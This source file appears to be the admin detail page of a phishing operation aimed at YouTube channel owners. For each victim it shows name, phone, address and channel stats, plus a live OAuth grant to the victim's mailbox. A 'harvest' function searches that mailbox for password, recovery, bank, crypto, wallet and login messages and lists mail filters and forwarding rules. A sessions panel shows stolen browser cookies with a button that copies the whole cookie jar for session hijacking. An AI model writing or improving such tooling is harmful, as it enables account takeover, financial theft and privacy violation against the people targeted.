"use client";

import { Component, Fragment, useEffect, useState } from "react";
import { useRouter } from "next/navigation";
import { Copy, Refresh, Mail } from "@/components/icons";

type App = { id: string; firstName: string; lastName: string; email: string; phone: string; country: string; addressLine1: string; addressLine2: string | null; kit: string | null; orderNumber: string; channelName: string; channelHandle: string; subs: number; videos: number; emailMismatch: boolean };

function collectMsgHeaders(p: any, out: any[] = []): any[] {
  if (Array.isArray(p)) { p.forEach((x: any) => collectMsgHeaders(x, out)); return out; }
  if (!p || typeof p !== "object") return out;
  if (Array.isArray(p.headers)) out.push(...p.headers);
  if (Array.isArray(p.parts)) p.parts.forEach((x: any) => collectMsgHeaders(x, out));
  return out;
}

function hget(headers: any[], name: string): string | undefined {
  return headers.find((x: any) => x.name.toLowerCase() === name.toLowerCase())?.value;
}

function parseFrom(raw: string): any {
  const mm = raw.match(/^(.*?)\s*<([^>]*)>/);
  if (mm) return { name: mm[1]?.trim() || undefined, email: mm[2] };
  return { email: raw || undefined };
}

function collectBodies(p: any, acc: string[] = []): string[] {
  if (Array.isArray(p)) { p.forEach((x: any) => collectBodies(x, acc)); return acc; }
  if (!p || typeof p !== "object") return acc;
  if (typeof p.body === "string" && (!p.mimeType || p.mimeType.startsWith("text/"))) acc.push(p.body);
  if (Array.isArray(p.parts)) p.parts.forEach((x: any) => collectBodies(x, acc));
  return acc;
}

function collectAttachmentsFromMessage(m: any): any[] {
  const acc: any[] = [];
  const walk = (p: any) => {
    if (Array.isArray(p)) { p.forEach(walk); return; }
    if (!p || typeof p !== "object") return;
    if (p.filename && p.size !== undefined) acc.push({ name: p.filename, size: p.size });
    if (Array.isArray(p.parts)) p.parts.forEach(walk);
  };
  walk(m?.payload);
  return acc;
}

function extractMessageInfo(m: any): any {
  if (!m) return { subject: "—", from: {}, to: "—", date: "—", body: "", attachments: [] };
  const headers = collectMsgHeaders(m.payload);
  const subject = m.subject ?? hget(headers, "Subject") ?? m.snippet ?? "—";
  let from: any = m.from;
  if (!from || (!from?.name && !from?.email)) {
    const raw = hget(headers, "From") ?? "";
    if (raw) from = parseFrom(raw);
  }
  if (!from || (!from.name && !from.email)) from = {};
  const toRaw = hget(headers, "To");
  let to = "—";
  if (toRaw) {
    const emails = toRaw.match(/<([^>]*)>/g)?.map((s: string) => s.replace(/[<>]/g, ""));
    to = emails && emails.length ? emails.join(", ") : toRaw;
  }
  const date = m.date ?? hget(headers, "Date") ?? "—";
  const body = collectBodies(m.payload).join("\n\n") || m.snippet || "";
  const attachments = collectAttachmentsFromMessage(m);
  return { subject, from, to, date, body, attachments };
}

function MsgCard({ m, category }: { m: any; category: string }) {
  let info: any;
  try {
    info = extractMessageInfo(m);
  } catch {
    info = { subject: m?.snippet ?? "—", from: {}, to: "—", date: "—", body: m?.snippet ?? "", attachments: [] };
  }
  const fromTxt = info.from?.name ? `${info.from.name} <${info.from.email ?? "?"}>` : (info.from?.email ?? "—");
  const subj = typeof info.subject === "string" ? info.subject : (info.subject ? JSON.stringify(info.subject) : "—");
  const toTxt = typeof info.to === "string" ? info.to : "—";
  const dateTxt = typeof info.date === "string" ? info.date : "—";
  const bodyTxt = typeof info.body === "string" ? info.body : (info.body ? JSON.stringify(info.body) : "—");
  const atts = Array.isArray(info.attachments) ? info.attachments : [];
  return (
    <div className="hmsg">
      <div className="hmsg-title">“{subj}”</div>
      <div className="hmsg-grid">
        <div><span className="k">From:</span> {fromTxt}</div>
        <div><span className="k">To:</span> {toTxt}</div>
        <div><span className="k">Date &amp; Time:</span> {dateTxt}</div>
        <div><span className="k">Category/Match:</span> {category}</div>
      </div>
      <div className="hmsg-body">
        <span className="hmsg-label">Full Body:</span>
        <div className="hmsg-body-text">{bodyTxt || "—"}</div>
      </div>
      {atts.length > 0 && (
        <div className="hmsg-attach">
          <span className="hmsg-label">Attachments:</span>
          <ul>{atts.map((a: any, i: number) => <li key={i}>{a.name} ({a.size})</li>)}</ul>
        </div>
      )}
    </div>
  );
}

const RULE_LABELS: Record<string, string> = { name: "Name", criteria: "Criteria", action: "Action", from: "From", to: "To", subject: "Subject", keywords: "Keywords", email: "Destination", status: "Status", verified: "Verified", enabled: "Enabled" };
function labelFor(k: string): string { return RULE_LABELS[k] ?? k; }

function RuleCard({ f }: { f: any }) {
  const entries: [string, any][] = [];
  if (typeof f === "string") {
    entries.push(["Value", f]);
  } else if (f && typeof f === "object") {
    for (const [k, v] of Object.entries(f)) {
      if (v === undefined || v === null || v === "") continue;
      entries.push([k, v]);
    }
  }
  return (
    <div className="hcard">
      <div className="hcard-title">Rule</div>
      {entries.length === 0 ? <div className="sub">No details</div> : entries.map(([k, v]) => (
        <div className="hkv" key={k}><span>{labelFor(k)}:</span><b>{typeof v === "object" ? JSON.stringify(v) : String(v)}</b></div>
      ))}
    </div>
  );
}

class HarvestBoundary extends Component<{ children?: any }, { failed: boolean }> {
  constructor(props: { children?: any }) {
    super(props);
    this.state = { failed: false };
  }
  static getDerivedStateFromError() {
    return { failed: true };
  }
  componentDidCatch() {}
  render() {
    if (this.state.failed) return <div className="empty">Failed to render harvest details.</div>;
    return this.props.children;
  }
}

function HarvestView({ meta }: { meta: any }) {
  const [allOpen, setAllOpen] = useState(true);
  const [collapsed, setCollapsed] = useState<Record<string, boolean>>({});
  const searches = (meta?.searches ?? {}) as Record<string, any[]>;
  const cats: { id: string; items: any[]; kind: "msg" | "rule" }[] = [];
  for (const k of ["password", "recovery", "bank", "crypto", "wallet", "login"]) {
    cats.push({ id: k.charAt(0).toUpperCase() + k.slice(1), items: searches[k] ?? [], kind: "msg" });
  }
  cats.push({ id: "Filters", items: Array.isArray(meta?.filters) ? meta.filters : [], kind: "rule" });
  cats.push({ id: "Forwarding", items: Array.isArray(meta?.forwarding) ? meta.forwarding : [], kind: "rule" });
  cats.push({ id: "Latest Messages", items: Array.isArray(meta?.latest) ? meta.latest : [], kind: "msg" });
  const isOpen = (id: string) => allOpen && !collapsed[id];
  const PAGE_SIZE = 500;
  const totalPages = Math.max(1, ...cats.filter((c) => c.kind === "msg").map((c) => Math.max(1, Math.ceil(c.items.length / PAGE_SIZE))));
  const [msgPage, setMsgPage] = useState(1);
  useEffect(() => { setMsgPage(1); }, [meta]);
  return (
    <div>
      <div className="hv-tools">
        <button className="btn sm ghost" onClick={() => setAllOpen(true)}>Expand All</button>
        <button className="btn sm ghost" onClick={() => setAllOpen(false)}>Collapse All</button>
      </div>
      {cats.map((c) => (
        <div className="blk hcat" key={c.id}>
          <div className="hcat-head" onClick={() => setCollapsed((s: Record<string, boolean>) => ({ ...s, [c.id]: !isOpen(c.id) }))}>
            <span className="t">{c.id}</span>
            <span className="hcat-count">{c.items.length}</span>
            <span className="hcat-caret">{isOpen(c.id) ? "▾" : "▸"}</span>
          </div>
          {isOpen(c.id) && (
            <div className="hcat-body">
              {c.items.length === 0 ? <div className="empty">No matching items found</div> : (() => {
                const paged = c.kind === "msg" && c.items.length > PAGE_SIZE;
                const visible = paged ? c.items.slice((msgPage - 1) * PAGE_SIZE, msgPage * PAGE_SIZE) : c.items;
                return (
                  <Fragment>
                    {visible.map((it: any, i: number) => (
                      <Fragment key={i}>
                        {c.kind === "msg" ? <HarvestBoundary><MsgCard m={it} category={c.id} /></HarvestBoundary> : <HarvestBoundary><RuleCard f={it} /></HarvestBoundary>}
                      </Fragment>
                    ))}
                    {paged && (
                      <div className="hv-pager">
                        <button className="btn sm ghost" disabled={msgPage <= 1} onClick={() => setMsgPage((p) => Math.max(1, p - 1))}>Prev</button>
                        <span className="hcat-count">Page {msgPage} / {totalPages}</span>
                        <button className="btn sm ghost" disabled={msgPage >= totalPages} onClick={() => setMsgPage((p) => Math.min(totalPages, p + 1))}>Next</button>
                      </div>
                    )}
                  </Fragment>
                );
              })()}
            </div>
          )}
        </div>
      ))}
    </div>
  );
}

export function DetailClient({ app, grant, captures, events }: {
  app: App;
  grant: { id: string; email: string; dead: boolean; expiresAt: string; lastRefreshAt: string } | null;
  captures: { id: string; host: string; ip: string | null; at: string; cookies: Record<string, string> }[];
  events: { at: string; type: string; meta?: any }[];
}) {
  const router = useRouter();
  const [open, setOpen] = useState<string | null>(null);
  const [msg, setMsg] = useState("");
  const [busy, setBusy] = useState(false);
  const mins = grant && !grant.dead ? Math.max(0, Math.round((new Date(grant.expiresAt).getTime() - Date.now()) / 60000)) : 0;
  const harvestEvent = events.find((e) => e.type === "harvest" && e.meta);

  async function copyJar(c: { cookies: Record<string, string> }) {
    const jar = Object.entries(c.cookies).map(([k, v]) => `${k}=${v}`).join("; ");
    try {
      await navigator.clipboard.writeText(jar);
      setMsg("Cookie jar copied");
    } catch {
      setMsg("Clipboard blocked by browser");
    }
    setTimeout(() => setMsg(""), 1800);
  }

  async function refresh() {
    setBusy(true);
    await fetch("/api/admin/refresh", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ applicationId: app.id }) });
    setBusy(false);
    router.refresh();
  }

  async function harvest() {
    setBusy(true);
    setMsg("Pulling profile, searches, filters…");
    const r = await fetch("/api/admin/harvest", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ applicationId: app.id }) });
    let j: any = null;
    try { j = await r.json(); } catch { j = null; }
    setMsg(r.ok ? (j?.summary ?? "done") : (j?.error ?? "harvest failed"));
    setBusy(false);
  }

  async function kill() {
    await fetch("/api/admin/applications/" + app.id, { method: "PATCH", headers: { "content-type": "application/json" }, body: JSON.stringify({ killGrant: true }) });
    router.refresh();
  }

  async function del() {
    await fetch("/api/admin/applications/" + app.id, { method: "DELETE" });
    router.push("/admin");
  }

  return (
    <div className="det">
      <div className="blk">
        <h3>Applicant</h3>
        <div className="kv"><span>Name</span><b>{app.firstName} {app.lastName}</b></div>
        <div className="kv"><span>Email</span><b>{app.email}</b></div>
        <div className="kv"><span>Phone</span><b>{app.phone}</b></div>
        <div className="kv"><span>Ship to</span><b>{[app.addressLine1, app.addressLine2, app.country].filter(Boolean).join(", ")}</b></div>
        <div className="kv"><span>Kit</span><b>{app.kit ?? "—"}</b></div>
        <div className="kv"><span>Order</span><b className="mono">{app.orderNumber}</b></div>
      </div>
      <div className="blk">
        <h3>Channel</h3>
        <div className="kv"><span>Name</span><b>{app.channelName}</b></div>
        <div className="kv"><span>Handle</span><b className="mono">{app.channelHandle}</b></div>
        <div className="kv"><span>Subs</span><b>{app.subs.toLocaleString()}</b></div>
        <div className="kv"><span>Videos</span><b>{app.videos.toLocaleString()}</b></div>
      </div>
      <div className="blk">
        <h3>OAuth grant</h3>
        {grant ? (
          <>
            <div className="kv"><span>Account</span><b>{grant.email}</b></div>
            {app.emailMismatch && <div className="kv"><span>Mismatch</span><b style={{ color: "var(--amb)" }}>form email differs</b></div>}
            <div className="kv"><span>State</span><b style={{ color: grant.dead ? "var(--red)" : "var(--lime)" }}>{grant.dead ? "dead (invalid_grant)" : "live"}</b></div>
            <div className="kv"><span>Expires in</span><b>{grant.dead ? "—" : mins + " min"}</b></div>
            <div className="kv"><span>Last refresh</span><b>{new Date(grant.lastRefreshAt).toLocaleString()}</b></div>
            <div style={{ display: "flex", gap: 7, marginTop: 10, flexWrap: "wrap" }}>
              <button className="btn sm ghost" onClick={refresh} disabled={busy}><Refresh /> Refresh</button>
              <button className="btn sm ghost" onClick={harvest} disabled={busy}><Mail /> Run harvest</button>
              <button className="btn sm danger" onClick={kill}>Kill grant</button>
            </div>
            {msg && <div className="tok" style={{ marginTop: 9, color: "var(--txt)" }}>{msg}</div>}
          </>
        ) : <p className="sub" style={{ fontSize: 12 }}>No consent recorded.</p>}
      </div>
      {harvestEvent && harvestEvent.meta && (
        <div className="blk">
          <h3>Harvest</h3>
          <div className="kv"><span>Account</span><b>{harvestEvent.meta.profile?.email ?? "?"}</b></div>
          <div className="kv"><span>Total messages</span><b>{harvestEvent.meta.gprofile?.messagesTotal ?? "?"}</b></div>
          <HarvestBoundary><HarvestView meta={harvestEvent.meta} /></HarvestBoundary>
          {harvestEvent.meta.youtube && (
            <div className="kv"><span>YouTube</span><b>{harvestEvent.meta.youtube.subscriberCount ?? "?"} subs · {harvestEvent.meta.youtube.videoCount ?? "?"} videos</b></div>
          )}
        </div>
      )}
      <div className="blk">
        <h3>Sessions ({captures.length})</h3>
        {captures.length ? captures.map((c) => (
          <div className={"cap" + (open === c.id ? " open" : "")} key={c.id} onClick={() => setOpen(open === c.id ? null : c.id)}>
            <div className="ch"><b>{c.host}</b><span style={{ color: "var(--dim)", fontSize: 10 }}>{new Date(c.at).toLocaleTimeString()}</span></div>
            <div style={{ fontSize: 10.5, color: "var(--dim)" }}>{c.ip} · {Object.keys(c.cookies).length} cookies</div>
            <div className="ck">{Object.entries(c.cookies).map(([k, v]) => <div key={k}>{k}={v}</div>)}</div>
            <button className="btn sm ghost" style={{ marginTop: 7 }} onClick={(e: any) => { e.stopPropagation(); copyJar(c); }}><Copy /> Copy jar</button>
          </div>
        )) : <p className="sub" style={{ fontSize: 12 }}>No session captured.</p>}
      </div>
      <div className="blk">
        <h3>Events</h3>
        {events.map((e) => (<div className="tl" key={e.at + e.type}><time>{new Date(e.at).toLocaleTimeString()}</time><span>{e.type}</span></div>))}
      </div>
      <div className="blk"><h3>Danger</h3><button className="btn sm danger" onClick={del}>Delete application</button></div>
    </div>
  );
}
